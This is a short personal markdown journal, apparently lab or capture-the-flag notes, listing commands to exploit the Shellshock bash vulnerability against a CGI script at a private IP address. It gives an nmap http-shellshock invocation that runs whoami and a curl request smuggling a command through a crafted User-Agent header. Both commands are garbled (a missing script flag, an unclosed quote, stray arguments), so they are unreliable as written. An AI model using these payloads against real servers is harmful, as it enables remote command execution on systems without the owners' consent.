# Journal 


## Useful commands
* sudo nmap -sV -p 80 http-shellshock --script-args uri=/cgi-bin/status,cmd="echo ; echo; /usr/bin/whoami
### If you do not have access to nmap use this command instead
* curl -H 'User-Agent: () { :; }; echo; echo; /bin/cat /usr/bin/whoami' bash -s :'' http://10.0.5.23/cgi-bin/status